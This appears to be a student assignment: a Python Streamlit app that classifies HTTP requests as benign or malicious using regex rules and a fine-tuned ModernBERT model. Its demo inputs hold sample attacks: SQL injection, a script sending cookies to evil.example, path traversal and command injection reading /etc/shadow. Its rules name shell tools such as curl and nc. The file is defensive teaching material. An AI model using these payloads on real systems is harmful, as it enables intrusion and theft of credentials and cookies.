#!/usr/bin/env python3
"""
Assignment 3: Web Attack Detection (Fine-Tuned ModernBERT-base)

Hybrid: heuristic rule flags + fine-tuned ModernBERT-base binary classification score.
Purpose: Classify HTTP requests/payloads as Benign or Malicious.
Safety: Human-in-the-loop review required; model output is not proof of compromise.
"""

import re
from urllib.parse import unquote

import streamlit as st
import torch
import torch.nn.functional as F
from transformers import AutoModelForSequenceClassification, AutoTokenizer

MODEL_NAME = "francisjump/web-attack-detection_finetuned_model_2.0"

DEMO_REQUESTS = [
    "GET /api/v1/courses?dept=ISOM&term=2026Fall HTTP/1.1",
    "GET /products?id=105' UNION SELECT username, password FROM users-- HTTP/1.1",
    "POST /comments HTTP/1.1 | body=<script>fetch('https://evil.example/steal?c='+document.cookie)</script>",
    "GET /download?file=../../../../etc/passwd HTTP/1.1",
    "POST /ping HTTP/1.1 | host=8.8.8.8; cat /etc/shadow",
]

STUDENT_ID = '21343455'

def rule_flags(payload: str) -> list[str]:
    """Deterministic heuristic checks for common web application attack signatures."""
    flags = []
    # Decode URL-encoded characters (%27, %3C, %2e%2e%2f) once for inspection
    decoded = unquote(payload)
    text = f"{payload}\n{decoded}"

    if re.search(r"(\b(union\s+select|select\s+.+\s+from|insert\s+into|drop\s+table|or\s+1\s*=\s*1)\b|--|/\*)", text, re.I):
        flags.append("sqli_pattern")
    if re.search(r"(<script\b|javascript:|onerror\s*=|onload\s*=|<iframe\b|document\.cookie)", text, re.I):
        flags.append("xss_pattern")
    if re.search(r"(\.\./|\.\.\\|/etc/passwd|windows/win\.ini)", text, re.I):
        flags.append("path_traversal_pattern")
    if re.search(r"(;|\|\||&&|\$\(|`)\s*(cat|ls|id|whoami|curl|wget|bash|sh|nc)\b", text, re.I):
        flags.append("command_injection_pattern")
    if re.search(r"(%00|\x00)", payload):
        flags.append("null_byte_injection")
    if len(payload) > 1000:
        flags.append("unusually_long_payload")

    return flags


@st.cache_resource
def load_model():
    device = torch.device("cpu")
    tokenizer = AutoTokenizer.from_pretrained(MODEL_NAME)
    model = AutoModelForSequenceClassification.from_pretrained(MODEL_NAME, num_labels=2)
    model.to(device)
    model.eval()
    return tokenizer, model


def model_score(text: str, tokenizer, model):
    inputs = tokenizer(text, return_tensors="pt", truncation=True, max_length=128, padding=True)
    with torch.no_grad():
        logits = model(**inputs).logits
        probs = F.softmax(logits, dim=-1)[0]
    pred_id = int(torch.argmax(probs).item())
    label = "Malicious" if pred_id == 1 else "Benign"
    return label, float(probs[pred_id].item())


def main():
    st.set_page_config(page_title="Web Attack Detection — Fine-Tuned ModernBERT-base", layout="centered")
    st.title("Web Attack Detection — Fine-Tuned ModernBERT-base")
    st.markdown(f"Student ID: {STUDENT_ID}")
    st.info("Note: This application is a teaching prototype, not a production security control.")

    examples = ["(type or paste your own request)"] + DEMO_REQUESTS
    pick = st.selectbox("Example HTTP Request / Payload", examples)
    default = "" if pick.startswith("(type") else pick
    payload = st.text_area("HTTP Request / Log-like Text", value=default, height=110)
    use_model = st.checkbox("Also run ModernBERT-base score", value=True)

    if st.button("Analyze", type="primary"):
        if not payload.strip():
            st.warning("Enter an HTTP request or payload first.")
            return
        flags = rule_flags(payload.strip())
        st.subheader("Rule flags")
        st.write(flags if flags else ["none"])
        tip = "review carefully" if flags else "no rule flags"
        st.write(f"**Tip:** {tip}")

        if use_model:
            with st.spinner("Loading model / scoring…"):
                tokenizer, model = load_model()
                label, conf = model_score(payload.strip(), tokenizer, model)
            st.subheader("Model score")
            if label == "Malicious":
                st.error(f"**Prediction:** {label} ({conf * 100:.2f}% confidence) — Escalate for human security review.")
            else:
                st.success(f"**Prediction:** {label} ({conf * 100:.2f}% confidence) — Appears benign, subject to standard monitoring.")


if __name__ == "__main__":
    main()
